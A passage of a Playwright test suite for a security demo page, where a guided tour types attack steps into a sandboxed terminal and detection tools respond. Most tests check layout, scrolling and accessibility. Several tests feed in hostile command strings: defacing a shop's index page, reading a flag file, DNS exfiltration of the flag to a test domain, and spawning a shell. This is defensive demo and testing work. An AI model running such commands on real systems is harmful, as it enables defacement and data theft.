      await input.press("Enter");
    };
    await step("look", "id");
    await expect(steps.locator('.tour__step[data-id="look"]')).toHaveAttribute("data-done", "true");
    await step("tamper", "echo pwned>/srv/shop/index.html;echo '{\"status\":\"defaced\"}'>/srv/shop/state.json");
    // The step's second command, offered once the first has done its part.
    await step("tamper", "cat /srv/shop/.flag");
    await expect(steps.locator('.tour__step[data-id="tamper"]')).toHaveAttribute("data-done", "true");
    await step("hide", "nslookup sdp-<flag>.x.exfil.sdp.test.");
    await expect(steps.locator('.tour__step[data-id="hide"]')).toHaveAttribute("data-done", "true");
    await step("caught", "sh -i");
    await expect(steps.locator('.tour__step[data-id="caught"]')).toHaveAttribute("data-done", "true", { timeout: 15_000 });
    // 5: the button is in the rail; the launcher's words and both pods show there, the cards being hidden.
    const five = steps.locator('.tour__step[data-id="compare"]');
    const launch = five.getByRole("button", { name: "Launch side by side" });
    await expect(page.locator(".launcher")).toBeHidden();
    await expect.poll(() => launch.getAttribute("aria-disabled"), { timeout: 15_000 }).toBe("false");
    await launch.click();
    await expect(five.locator(".tour__launch")).toHaveAttribute("aria-live", "polite");
    await expect(five.locator(".tour__launch")).toContainText(/queued as run [0-9a-f]+\. Both pods show here/, { timeout: 10_000 });
    await expect(five).toHaveAttribute("data-done", "true", { timeout: 20_000 });
    // While that run plays out the button (now "Run it again") is off and says why.
    const again = five.locator(".tour__btn[data-scenario]");
    if (await again.count()) await expect(again).toHaveAttribute("aria-disabled", "true");
    await expect(five.locator(".tour__twin dt")).toHaveText(["With response", "Without response"]);
    await expect(five.locator(".tour__twin dd").first()).toContainText(/Talon deleted the pod in [\d.]+ (ms|s)/, { timeout: 20_000 });
    await expect(five.locator(".tour__twin dd").nth(1)).toContainText(/nothing answered/, { timeout: 20_000 });
    // No mark on the hidden card.
    await expect(page.locator('.scenario[data-suggested="true"]')).toHaveCount(0);
    expect(problems).toEqual([]);
  });

  test("step 5 pressed: both pods' lines change live under it with nothing scrolled, and 'Watch it side by side' brings the side-by-side view into view", { tag: "@default" }, async ({ page, isMobile }) => {
    test.setTimeout(90_000);
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=3000");
    const steps = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    const input = term.locator("#term-input");
    if (isMobile) await page.locator("#tour .tour").getByRole("button", { name: "Show the steps" }).click();
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    for (const cmd of ["id", "echo pwned>/srv/shop/index.html;echo '{\"status\":\"defaced\"}'>/srv/shop/state.json", "cat /srv/shop/.flag", "nslookup sdp-<flag>.x.exfil.sdp.test.", "sh -i"]) {
      await expect(term.locator(".term__send")).toBeEnabled({ timeout: 10_000 });
      await input.fill(cmd);
      await input.press("Enter");
    }
    await expect(steps.locator('.tour__step[data-id="caught"]')).toHaveAttribute("data-done", "true", { timeout: 15_000 });
    const five = steps.locator('.tour__step[data-id="compare"]');
    const launch = five.locator(".tour__btn[data-scenario]");
    await expect.poll(() => launch.getAttribute("aria-disabled"), { timeout: 15_000 }).toBe("false");
    await launch.click();
    // On a phone the browser's scroll anchoring may move scrollY to keep what is on screen still as the
    // lines below the terminal change: there the terminal's place in the document must hold; on a
    // desktop scrollY itself.
    const y = await page.evaluate(() => scrollY);
    const termTop = () => term.evaluate((el) => Math.round(el.getBoundingClientRect().top + scrollY));
    const top0 = await termTop();
    const rows = five.locator(".tour__twin dd");
    await expect(five.locator(".tour__twin dt")).toHaveText(["With response", "Without response"]);
    const first = [await rows.nth(0).textContent(), await rows.nth(1).textContent()];
    // Both lines move on as the run plays out: detected, answered / still running and counting.
    await expect(rows.nth(0)).toContainText(/Talon deleted the pod in [\d.]+ (ms|s)\./, { timeout: 20_000 });
    await expect(rows.nth(1)).toContainText(/Falco detected it at \d\d:\d\d:\d\d.*nothing answered/, { timeout: 20_000 });
    expect(await rows.nth(0).textContent()).not.toBe(first[0]);
    expect(await rows.nth(1).textContent()).not.toBe(first[1]);
    await expect(five.locator(".tour__armstate").first()).toHaveAttribute("aria-live", "polite");
    // Nothing scrolled the page for the visitor.
    expect(await termTop()).toBe(top0);
    if (!isMobile) expect(await page.evaluate(() => scrollY)).toBe(y);
    // The visitor's press: the side-by-side view opens (in the default view too) and comes into view.
    const consoleEl = page.locator("#console");
    await expect(consoleEl).toBeHidden();
    await five.getByRole("button", { name: "Watch it side by side" }).click();
    await expect(consoleEl).toBeVisible();
    await expect(page.locator("#console-title")).toBeInViewport();
    await expect(consoleEl.locator(".twin")).toBeVisible();
    await expect(consoleEl.locator(".twin__arm")).toHaveCount(2);
    expect(problems).toEqual([]);
  });

  test("step 5 pressed after the tour's terminal session: the button says Starting… at once, then the API's wait after a terminal run with its countdown, in the rail of both views", { tag: "@default" }, async ({ page, isMobile }) => {
    test.setTimeout(90_000);
    const problems = guardConsole(page);
    // The mock waits after a terminal run as the API does (ADR 0015 amendment 2026-10-13).
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=3000&mock-terminal-wait=1");
    const steps = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    const input = term.locator("#term-input");
    if (isMobile) await page.locator("#tour .tour").getByRole("button", { name: "Show the steps" }).click();
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    for (const cmd of ["id", "echo pwned>/srv/shop/index.html;echo '{\"status\":\"defaced\"}'>/srv/shop/state.json", "cat /srv/shop/.flag", "nslookup sdp-<flag>.x.exfil.sdp.test.", "sh -i"]) {
      await expect(term.locator(".term__send")).toBeEnabled({ timeout: 10_000 });
      await input.fill(cmd);
      await input.press("Enter");
    }
    await expect(steps.locator('.tour__step[data-id="caught"]')).toHaveAttribute("data-done", "true", { timeout: 15_000 });
    const five = steps.locator('.tour__step[data-id="compare"]');
    const launch = five.locator(".tour__btn[data-scenario]");
    await expect.poll(() => launch.getAttribute("aria-disabled"), { timeout: 15_000 }).toBe("false");
    // The mock's request answers in ~30 ms: slow it so the pressed state can be seen.
    await page.evaluate(() => {
      const f = window.fetch;
      window.fetch = (input, init) => (String(input).includes("/api/attack/") ? new Promise((r) => setTimeout(r, 600)).then(() => f(input, init)) : f(input, init));
    });
    // What the button showed while pressed, recorded as it happens: a slow runner can read it only
    // after the launcher's answer has redrawn it.
    // (The rail redraws its steps: the observer watches the rail, and reads whichever button is in it.)
    await steps.evaluate((rail) => {
      const seen: string[] = ((window as unknown as { __launchSeen: string[] }).__launchSeen = []);
      const note = () => {
        const b = rail.querySelector('.tour__step[data-id="compare"] .tour__btn[data-scenario]');
        if (b) seen.push(`${b.textContent}|${b.getAttribute("aria-busy")}`);
      };
      new MutationObserver(note).observe(rail, { attributes: true, childList: true, characterData: true, subtree: true });
    });
    await launch.click();
    await expect.poll(() => page.evaluate(() => (window as unknown as { __launchSeen: string[] }).__launchSeen)).toContain("Starting…|true");
    const line = five.locator(".tour__launch");
    await expect(line).toContainText("After a terminal session the next run waits as long as the session held the cluster (yours: ", { timeout: 10_000 });
    await expect(line).not.toContainText("a few attacks per 10 minutes");
    await expect(line.locator(".tour__launchcount")).toContainText(/Unlocks in \d+(:\d\d| s)/);
    await expect(launch).toHaveText("Launch side by side");
    await expect(launch).toHaveAttribute("aria-disabled", "true");
    await expect(launch).not.toHaveAttribute("aria-busy", "true");
    // Technical Mode keeps the line in the rail: the launcher's own is far below it.
    await page.locator("#tech-toggle").click();
    await expect(line).toBeVisible();
    expect(problems).toEqual([]);
  });

  test("a step's chip pressed while the last command's 202 is still in flight says so, fills in once that command is done, and Enter runs it", { tag: "@default" }, async ({ page, isMobile }) => {
    // The command's end can reach the page before its 202 does (the stream beats the POST): the tour
    // moves on, and its next chip is pressed while the terminal still holds the one-command lock.
    await page.addInitScript(() => {
      const json = Response.prototype.json;
      Response.prototype.json = function (this: Response) {
        const body = json.call(this);
        return this.status === 202 ? body.then((v: unknown) => new Promise((ok) => setTimeout(() => ok(v), 1500))) : body;
      };
    });
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-speed=0.3");
    const steps = page.locator("#tour-steps");
    const term = page.locator("#terminal");
    const input = term.locator("#term-input");
    if (isMobile) await page.locator("#tour .tour").getByRole("button", { name: "Show the steps" }).click();
    const current = (id: string) => steps.locator(`.tour__step[data-id="${id}"][data-current="true"]`);
    await current("look").locator(".tour__btn").click();
    await expect(input).toHaveValue("id", { timeout: 10_000 });
    await input.press("Enter");
    await expect(steps.locator('.tour__step[data-id="look"]')).toHaveAttribute("data-done", "true");
    await expect(term.locator(".term__send")).toBeDisabled();
    await current("tamper").locator(".tour__btn").click();
    await expect(term.locator("#term-hint")).toContainText("it fills in once the current command finishes");
    await expect(input).toHaveValue("");
    await expect(input).toHaveValue(/^echo pwned/, { timeout: 10_000 });
    await expect(term.locator(".term__send")).toBeEnabled();
    await input.press("Enter");
    await expect(input).toHaveValue("");
    await expect(term.locator(".term__cmd .term__line--in")).toHaveCount(2, { timeout: 10_000 });
    expect(problems).toEqual([]);
  });

  test("the terminal keeps one height: six commands later its box is as tall as before, the page has not moved, and each 'why?' is folded to a line", async ({ page }) => {
    await page.goto("/?mock=1&mock-speed=0.3");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    const input = term.locator("#term-input");
    await expect(input).toBeEnabled({ timeout: 10_000 });
    // The output at the top, with up to 80 px of the page above it in view - but never so much that the
    // input leaves the screen: Chrome scrolls a partly hidden input's caret into view on every key
    // press (1-2 px on a phone with the mock banner), and that is the browser answering a keystroke,
    // not the page moving. Instant, not the page's smooth scrolling: `before` is read once the page
    // has stopped, not halfway through the animation.
    await page.evaluate(() => document.querySelector(".term__out")?.scrollIntoView({ behavior: "instant", block: "start" }));
    await page.evaluate(() => {
      const below = innerHeight - (document.getElementById("term-input") as HTMLElement).getBoundingClientRect().bottom;
      scrollBy({ top: -Math.min(80, Math.max(0, Math.floor(below) - 4)), behavior: "instant" });
    });
    const inView = () => input.evaluate((e) => { const r = e.getBoundingClientRect(); return r.top >= 0 && r.bottom <= innerHeight; });
    expect(await inView(), "the input is on screen before the first key").toBe(true);
    const h = () => term.locator(".term__out").evaluate((e) => Math.round(e.getBoundingClientRect().height));
    const before = { out: await h(), y: await page.evaluate(() => scrollY) };
    expect(before.out).toBeGreaterThan(200);
    const cmds = ["id", "ps", "hostname", "ls -la /srv/shop", "grep Cap /proc/self/status", "cat /srv/shop/.flag"];
    for (const [i, cmd] of cmds.entries()) {
      await input.fill(cmd);
      await input.press("Enter");
      await expect(term.locator(".term__cmd .term__explain")).toHaveCount(i + 1, { timeout: 10_000 });
      await expect(input).toBeEnabled({ timeout: 10_000 });
    }
    await expect(term.locator(".term__cmd")).toHaveCount(6);
    expect(await h()).toBe(before.out);
    // Not a pixel: six commands of output, explanations and run updates later, the page is where it was.
    expect(await page.evaluate(() => scrollY)).toBe(before.y);
    expect(await inView()).toBe(true);
    // The output scrolls inside, at its bottom; the explanations are one line each, opened on a press.
    const out = await term.locator(".term__out").evaluate((e) => ({ sh: e.scrollHeight, ch: e.clientHeight, top: e.scrollTop }));
    if (out.sh > out.ch) expect(out.top + out.ch).toBeGreaterThanOrEqual(out.sh - 8);
    const why = term.locator(".term__explain").first();
    await expect(why.locator("summary")).toHaveText("why?");
    await expect(why.locator("p")).toBeHidden();
  });

  for (const view of ["Technical Mode", "the default view"]) {
  test(`'Do this step' marks what it picked - the input it filled and the command's chip - with a ring and a 'Step n' tag that stays until the step is done (${view})`, { tag: view === "the default view" ? "@default" : [] }, async ({ page }) => {
    await page.goto("/?mock=1&mock-speed=0.3");
    const tour = page.locator("#tour-steps");
    if (!(await tour.isVisible())) await page.locator("#tour .tour").locator(".tour__btn").click();
    else await tour.locator('.tour__step[data-current="true"] .tour__btn').click();
    const form = page.locator("#terminal .term__form");
    await expect(page.locator("#term-input")).toHaveValue("id", { timeout: 10_000 });
    await expect(form).toHaveAttribute("data-suggested", "true");
    await expect(form).toHaveAttribute("data-step", "1");
    expect(await form.evaluate((e) => getComputedStyle(e, "::after").content)).toBe('"Step 1"');
    expect(await form.evaluate((e) => getComputedStyle(e).outlineStyle)).toBe("solid");
    // The palette's chip too, where the palette is shown.
    if (view === "Technical Mode") await expect(page.locator('#terminal .term__chip[data-id="whoami"]')).toHaveAttribute("data-suggested", "true");
    // Not a flash: still there five seconds on.
    await page.waitForTimeout(5_000);
    await expect(form).toHaveAttribute("data-suggested", "true");
    // The step is done: the mark goes.
    await page.locator("#term-input").press("Enter");
    await expect(page.locator('#tour-steps .tour__step[data-id="look"]')).toHaveAttribute("data-done", "true");
    await expect(form).not.toHaveAttribute("data-suggested", "true");
    await expect(page.locator('#terminal .term__chip[data-suggested="true"]')).toHaveCount(0);
  });
  }


  test("the tour's side panel never scrolls inside: all six steps in view at 1440x900 and 1920x1080, with four notices the newest two and 'Earlier notices (n)'", async ({ page, isMobile }) => {
    test.skip(isMobile, "the side panel is a wide-screen layout");
    test.setTimeout(90_000);
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=2000");
    const term = page.locator("#terminal");
    const panel = page.locator("#tour .tour");
    const fits = () => panel.evaluate((el) => ({ sh: el.scrollHeight, ch: el.clientHeight, top: el.getBoundingClientRect().top, bottom: el.getBoundingClientRect().bottom, vh: innerHeight }));
    // Four notices: the DNS trick's SIEM incident, then a shell caught twice (Falco and Talon each time).
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await term.getByRole("button", { name: "nslookup sdp-<flag>.x.exfil.sdp.test." }).click();
    await expect(page.locator("#tour-steps .tour__notice--siem")).toHaveCount(1, { timeout: 25_000 });
    await term.getByRole("button", { name: "sh -i", exact: true }).click();
    await expect(page.locator("#tour-steps .tour__notice")).toHaveCount(3, { timeout: 20_000 });
    await term.getByRole("button", { name: "Run another session" }).click();
    const open = term.getByRole("button", { name: /Open the terminal/ });
    if (await open.isVisible()) await open.click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await term.getByRole("button", { name: "sh -i", exact: true }).click();
    await expect.poll(() => page.locator("#tour-steps .tour__notice").count(), { timeout: 20_000 }).toBeGreaterThanOrEqual(4);
    // A notice can still arrive (Talon's after Falco's on a slow runner): the counts below are read
    // against what is there at each check, not one number taken early.
    const all = page.locator("#tour-steps .tour__notice");
    await expect(page.locator("#tour-steps .tour__notice:visible")).toHaveCount(2);
    const more = panel.getByRole("button", { name: /^Earlier notices \(\d+\)$/ });
    await expect.poll(async () => (await more.textContent()) === `Earlier notices (${(await all.count()) - 2})`).toBe(true);
    await expect(more).toHaveAttribute("aria-expanded", "false");
    for (const [width, height] of [
      [1440, 900],
      [1920, 1080],
    ]) {
      await page.setViewportSize({ width, height });
      await page.evaluate(() => document.querySelector("#tour")?.scrollIntoView({ behavior: "instant" }));
      await page.waitForTimeout(150);
      await expect(panel.locator(".tour__step")).toHaveCount(6);
      // Every step on screen (a CI font a little wider than ours may push the last row's edge; the
      // point is that nothing is scrolled away inside the panel).
      for (const step of await panel.locator(".tour__step").all()) await expect(step).toBeInViewport({ ratio: 0.5 });
      const m = await fits();
      expect(m.sh).toBeLessThanOrEqual(m.ch);
      expect(m.bottom).toBeLessThanOrEqual(m.vh + 24);
    }
    // The earlier one opens in place: the panel grows with the page, still never scrolls inside.
    await more.click();
    await expect.poll(async () => (await page.locator("#tour-steps .tour__notice:visible").count()) === (await all.count())).toBe(true);
    await expect(panel.getByRole("button", { name: "Fewer notices" })).toHaveAttribute("aria-expanded", "true");
    const m = await fits();
    expect(m.sh).toBeLessThanOrEqual(m.ch);
    // No chip, no fade: nothing about an inner scroll is left.
    await expect(panel.locator(".tour__newchip")).toHaveCount(0);
    await expect.poll(() => panel.evaluate((el) => [getComputedStyle(el).overflowY, getComputedStyle(el).maskImage])).toEqual(["visible", "none"]);
  });

  test("the page is the project alone: no About, skills or projects; the footer links to About on the landing page", async ({ page }) => {
    // Owner decision 2026-10-14: what is about Hubert lives on the landing page, the shared place.
    await page.goto("/?mock=1");
    for (const id of ["about", "skills", "projects", "aboutbar"]) await expect(page.locator(`#${id}`), id).toHaveCount(0);
    await expect(page.getByText("Cyber Security Engineer")).toHaveCount(0);
    await expect(page.locator('a[href="#about"]')).toHaveCount(0);
    await expect(page.locator('footer.site-footer a[href="/#about"]')).toHaveText("About me");
  });

  test("the header's mark is the prompt in the brand's green", async ({ page }) => {
    await page.goto("/?mock=1");
    const mark = page.locator(".site-header .brand__mark");
    await expect(mark).toHaveText(">_");
    await expect(mark).toHaveAttribute("aria-hidden", "true");
    for (const theme of ["dark", "light"]) {
      await page.evaluate((t) => (document.documentElement.dataset.theme = t), theme);
      const m = await mark.evaluate((el) => {
        const cs = getComputedStyle(el);
        return { color: cs.color, respond: getComputedStyle(document.documentElement).getPropertyValue("--respond").trim(), weight: cs.fontWeight, family: cs.fontFamily };
      });
      const hex = (h: string) => `rgb(${parseInt(h.slice(1, 3), 16)}, ${parseInt(h.slice(3, 5), 16)}, ${parseInt(h.slice(5, 7), 16)})`;
      expect(m.color).toBe(hex(m.respond));
      expect(Number(m.weight)).toBeGreaterThanOrEqual(700);
      expect(m.family).toMatch(/mono/i);
    }
  });

  test("the hero diagram's ambient traffic: a glowing dot runs the request path and the loop while the diagram is on screen, pauses off screen, and is not drawn under reduced motion", async ({ page, isMobile }) => {
    await page.goto("/?mock=1");
    const svg = isMobile ? "#diagram .dg-narrow svg" : "#diagram .dg-wide svg";
    const prefix = isMobile ? "dgn" : "dg";
    await expect(page.locator(`${svg} .dg-dot`)).toHaveCount(2);
    await expect(page.locator("#diagram")).toHaveAttribute("data-ambient", "on");
    const style = (sel: string) =>
      page.locator(sel).first().evaluate((el) => {
        const cs = getComputedStyle(el);
        return { name: cs.animationName, state: cs.animationPlayState, display: cs.display, path: cs.offsetPath };
      });
    let m = await style(`#${prefix}-dot-req`);
    expect(m).toMatchObject({ name: `dg-tr-${prefix}-req`, state: "running", display: "inline" });
    expect(m.path).toMatch(/^path\("M/);
    expect((await style(`#${prefix}-dot-loop`)).name).toBe(`dg-tr-${prefix}-loop`);
    expect((await style(`#${prefix}-glow-gateway-site`)).name).toBe(`dg-tr-${prefix}-gateway-site`);
    // It moves: two moments of its round put the dot in two places.
    const at = (ms: number) =>
      page.evaluate(
        ([id, t]) => {
          const dot = document.getElementById(id as string) as unknown as SVGGraphicsElement;
          for (const a of dot.getAnimations()) a.currentTime = t as number;
          const r = dot.getBoundingClientRect();
          return [Math.round(r.x), Math.round(r.y)];
        },
        [`${prefix}-dot-req`, ms],
      );
    expect(await at(500)).not.toEqual(await at(1800));
    // The side edges (the twin's syscalls, the logs to the SIEM) carry no glow.
    await expect(page.locator(`${svg} .dg-edge--side .dg-glow`)).toHaveCount(0);
    // Off screen: paused.
    await page.evaluate(() => document.querySelector("footer.site-footer")?.scrollIntoView({ behavior: "instant" }));
    await expect(page.locator("#diagram")).toHaveAttribute("data-ambient", "off");
    m = await style(`#${prefix}-dot-req`);
    expect(m.state).toBe("paused");
    // Reduced motion: not drawn at all.
    await page.emulateMedia({ reducedMotion: "reduce" });
    await page.reload();
    m = await style(`#${prefix}-dot-req`);
    expect(m.display).toBe("none");
  });

  test("on a wide screen the attack section widens: the terminal and This run left, the tour's rail right, the commands across both; the sticky panel is never cut at its top", async ({ page, isMobile }) => {
    test.skip(isMobile, "the wide layout is a desktop layout");
    for (const [width, height] of [
      [1920, 1080],
      [2560, 1440],
    ]) {
      await page.setViewportSize({ width, height });
      await page.goto("/?mock=1&mock-speed=0.3&mock-siem-delay=3000");
      const term = page.locator("#terminal");
      await term.getByRole("button", { name: /Open the terminal/ }).click();
      await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
      await term.getByRole("button", { name: "nslookup sdp-<flag>.x.exfil.sdp.test." }).click();
      await expect(page.locator("#tour-steps .tour__notice--siem")).toHaveCount(1, { timeout: 20_000 });
      const m = await page.evaluate(() => {
        const r = (sel: string) => document.querySelector(sel)!.getBoundingClientRect();
        return { wrap: r("#attack > .wrap"), grid: r(".term__grid"), side: r(".term__side"), out: r(".term__out"), tour: r("#tour .tour"), palette: r(".term__palette"), stage: r(".attack-stage"), vw: innerWidth };
      });
      expect(m.wrap.width).toBeGreaterThan(1300);
      expect(m.wrap.width).toBeLessThanOrEqual(1600);
      expect(Math.abs((await page.locator(".site-header .brand").evaluate((el) => el.getBoundingClientRect().left)) - (await page.locator("#attack > .wrap > .section__head").evaluate((el) => el.getBoundingClientRect().left)))).toBeLessThan(2);
      expect(m.tour.left).toBeGreaterThanOrEqual(m.grid.right);
      expect(m.side.width).toBeGreaterThanOrEqual(300);
      expect(m.out.width).toBeGreaterThanOrEqual(600);
      // The commands run the whole stage, under both columns.
      expect(Math.abs(m.palette.width - m.stage.width)).toBeLessThan(2);
      expect(m.palette.top).toBeGreaterThanOrEqual(m.grid.bottom);
      // The output is no taller than "This run" makes the row: no empty box.
      expect(m.out.height).toBeLessThanOrEqual(m.side.height + 2);
      // Scrolled into the session, the panel stays whole: nothing of it scrolled away inside, its
      // top under the header while its row has room, with the row (never past it) otherwise.
      await page.evaluate(() => document.querySelector(".term__grid")?.scrollIntoView({ behavior: "instant" }));
      await page.evaluate(() => scrollBy(0, 120));
      await page.waitForTimeout(100);
      const p = await page.evaluate(() => {
        const tour = document.querySelector("#tour .tour") as HTMLElement;
        const first = tour.firstElementChild as HTMLElement;
        return { top: tour.getBoundingClientRect().top, row: document.querySelector(".term__grid")!.getBoundingClientRect().top, header: document.querySelector(".site-header")!.getBoundingClientRect().bottom, scrollTop: tour.scrollTop, firstTop: first.getBoundingClientRect().top, bottom: tour.getBoundingClientRect().bottom, vh: innerHeight };
      });
      expect(p.top).toBeGreaterThanOrEqual(Math.min(p.header, p.row));
      expect(p.scrollTop).toBe(0);
      expect(p.firstTop).toBeGreaterThanOrEqual(p.top - 1);
      expect(p.bottom).toBeLessThanOrEqual(p.vh + 1);
      await noHorizontalScroll(page);
    }
  });

  test("at 1440x900 the tour is a panel beside the terminal, whole: under the header while its row has room, with the row otherwise, never scrolled inside", async ({ page, isMobile }) => {
    test.skip(isMobile, "the side panel is a wide-screen layout");
    await page.setViewportSize({ width: 1440, height: 900 });
    await page.goto("/?mock=1&mock-speed=0.3");
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    for (const name of ["id", "ps", "ls -la /srv/shop", "grep Cap /proc/self/status", "cat /srv/shop/.flag", "hostname"]) {
      await term.getByRole("button", { name, exact: true }).click();
      await expect(term.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    }
    const rects = () =>
      page.evaluate(() => {
        const r = (sel: string) => document.querySelector(sel)!.getBoundingClientRect();
        return { tour: r("#tour .tour"), wrap: r("#tour"), term: r("#terminal .term__grid"), termWrap: r("#terminal .term__grid"), header: r(".site-header"), vh: innerHeight };
      });
    await page.evaluate(() => document.getElementById("terminal")?.scrollIntoView({ behavior: "instant" }));
    let m = await rects();
    // Beside: the panel's column starts where the terminal's ends, on the same row.
    expect(m.tour.left).toBeGreaterThanOrEqual(m.term.right);
    expect(Math.abs(m.wrap.top - m.termWrap.top)).toBeLessThan(2);
    expect(m.term.width).toBeGreaterThan(700);
    // The row is the output's height (capped), so the panel and the terminal show together: scrolled
    // on through the section, the panel keeps under the header while its row has room, then goes with
    // the row (as "This run" does); nothing of it is ever scrolled away inside it.
    expect(m.tour.bottom).toBeLessThanOrEqual(m.term.bottom + 1);
    for (let i = 0; i < 4; i++) {
      await page.evaluate(() => scrollBy(0, 150));
      await page.waitForTimeout(100);
      m = await rects();
      expect(m.tour.top).toBeGreaterThanOrEqual(Math.min(m.header.bottom, m.term.top));
      expect(m.tour.bottom).toBeLessThanOrEqual(m.term.bottom + 1);
      expect(await page.locator("#tour .tour").evaluate((el) => el.scrollTop)).toBe(0);
    }
  });

  test("on a first visit every section is open; one the visitor folds stays folded across a reload", async ({ page }) => {
    // 2026-10-17 (the owner): a first-time visitor (no stored choices) does not have to open each
    // section by hand.
    await page.goto("/?mock=1");
    await expect(page.locator("#diagram")).toBeVisible();
    for (const id of ["attack", "correlation", "how", "evidence", "posture", "verify"]) {
      await expect(page.locator(`#${id}-title > button.section__toggle`), id).toHaveAttribute("aria-expanded", "true");
      await expect(page.locator(`#${id}-body`), id).toBeVisible();
    }
    expect(await page.evaluate(() => document.documentElement.dataset.folded)).toBeUndefined();
    // Folding one and reloading keeps it folded (the stored choice wins over the default).
    await page.locator("#posture-title > button").click();
    await expect(page.locator("#posture-body")).toBeHidden();
    await page.reload();
    await expect(page.locator("#posture-body")).toBeHidden();
    await expect(page.locator("#how-body")).toBeVisible();
  });

  test("a section's heading folds it: the body hides, aria-expanded flips, the choice survives a reload; by keyboard too", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const btn = page.locator("#posture-title > button.section__toggle");
    await expect(btn).toHaveAttribute("aria-expanded", "true");
    await expect(btn).toHaveAttribute("aria-controls", "posture-body");
    await expect(page.locator("#posture-panel .tile").first()).toBeVisible();
    await btn.click();
    await expect(btn).toHaveAttribute("aria-expanded", "false");
    await expect(page.locator("#posture-body")).toBeHidden();
    await expect(page.locator("#posture .section__lead")).toBeHidden();
    // Folded keeps the eyebrow (the section's number) and the title.
    await expect(page.locator("#posture .eyebrow")).toBeVisible();
    await expect(btn).toBeVisible();
    await page.reload();
    await expect(btn).toHaveAttribute("aria-expanded", "false");
    await expect(page.locator("#posture-body")).toBeHidden();
    await expect(page.locator("#how-body")).toBeVisible();
    // Unfolded, the posture that was fetched while folded is drawn.
    await btn.focus();
    await page.keyboard.press("Enter");
    await expect(btn).toHaveAttribute("aria-expanded", "true");
    await expect(page.locator("#posture-panel .tile").first()).toBeVisible();
    await page.keyboard.press("Space");
    await expect(btn).toHaveAttribute("aria-expanded", "false");
    await page.reload();
    await expect(page.locator("#posture-body")).toBeHidden();
    // The attack section folds and unfolds with its terminal intact.
    const attack = page.locator("#attack-title > button");
    await attack.click();
    await expect(page.locator("#terminal")).toBeHidden();
    await attack.click();
    await expect(page.locator("#terminal .term-start__btn")).toBeVisible();
    expect(problems).toEqual([]);
  });

  test("a link to a folded section opens it: the footer's #verify, the hero's #attack, a typed hash, a page opened at one", async ({ page }) => {
    await openSections(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    for (const id of ["verify", "attack", "evidence", "posture"]) await page.locator(`#${id}-title > button`).click();
    await page.reload();
    for (const id of ["verify", "attack", "evidence", "posture"]) await expect(page.locator(`#${id}-body`)).toBeHidden();
    // The page has its full height first: a smooth scroll does not follow the correlation appearing above it.
    await expect(page.locator("#correlation .corr-matrix")).toBeVisible();
    await expect(page.locator("#hero-stats .herostats__num").first()).toBeVisible();
    await page.locator('footer.site-footer a[href="#verify"]').click();
    await expect(page.locator("#verify-title > button")).toHaveAttribute("aria-expanded", "true");
    await expect(page.locator("#verify-panel")).toBeVisible();
    await expect(page.locator("#verify-title")).toBeInViewport();
    await page.locator("#hero-cta").click();
    await expect(page.locator("#attack-body")).toBeVisible();
    await expect(page.locator("#attack-title")).toBeInViewport();
    await page.evaluate(() => (location.hash = "#evidence"));
    await expect(page.locator("#evidence-body")).toBeVisible();
    await expect(page.locator("#evidence-title")).toBeInViewport();
    await page.goto("/?mock=1#posture");
    await expect(page.locator("#posture-body")).toBeVisible();
    await expect(page.locator("#posture-title")).toBeInViewport();
    expect(problems).toEqual([]);
  });

  test("folded at first paint: with the module script held back, theme.ts and the stylesheet fold a folded section alone", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1");
    await page.locator("#posture-title > button").click();
    await page.route(/\/assets\/main-[^/]*\.js$/, (route) => route.abort());
    await page.reload();
    expect(await page.evaluate(() => document.documentElement.dataset.folded)).toBe("posture");
    await expect(page.locator("#posture-body")).toBeHidden();
    await expect(page.locator("#posture .section__lead")).toBeHidden();
    await expect(page.locator("#posture-title")).toBeVisible();
    await expect(page.locator("#how-body")).toBeVisible();
  });

  test("a reload keeps the visitor's scroll position: no jump to the hash because a section above it is folded", async ({ page }) => {
    await openSections(page);
    await page.goto("/?mock=1#posture");
    await expect(page.locator("#correlation .corr-matrix")).toBeVisible();
    await page.locator("#evidence-title > button").click();
    await expect(page.locator("#evidence-body")).toBeHidden();
    await page.evaluate(() => window.scrollTo(0, (document.getElementById("verify") as HTMLElement).getBoundingClientRect().top + scrollY - 200));
    const y = await page.evaluate(() => scrollY);
    await page.reload();
    await expect(page.locator("#evidence-body")).toBeHidden();
    await expect(page.locator("#correlation .corr-matrix")).toBeVisible();
    // theme.ts's stand-in is gone once the buttons fold the section themselves.
    expect(await page.evaluate(() => document.documentElement.dataset.folded)).toBeUndefined();
    // The browser restores what it can (the mock's panels arrive after the load, so it may fall short of
    // y), and the visitor is not left at #posture. The browser's restoration comes after the module here,
    // so the unit test (a reload faked) is what pins sections.ts's own decision.
    await page.waitForTimeout(1500);
    const at = await page.evaluate(() => ({ y: scrollY, posture: (document.getElementById("posture") as HTMLElement).getBoundingClientRect().top }));
    expect(at.y).toBeGreaterThan(0);
    expect(Math.abs(at.posture)).toBeGreaterThan(300);
    expect(y).toBeGreaterThan(0);
  });

  for (const wide of [false, true]) {
    const fonts = wide ? " (a wide font forced in)" : "";

    test(`the section toggles fit 360 and 320 px, open and folded${fonts}`, async ({ page }) => {
    await openSections(page);
      if (wide) await wideFonts(page);
      const past = () =>
        page.evaluate(() =>
          [...document.querySelectorAll(".section__toggle, .section__toggle *")]
            .filter((e) => {
              const r = e.getBoundingClientRect();
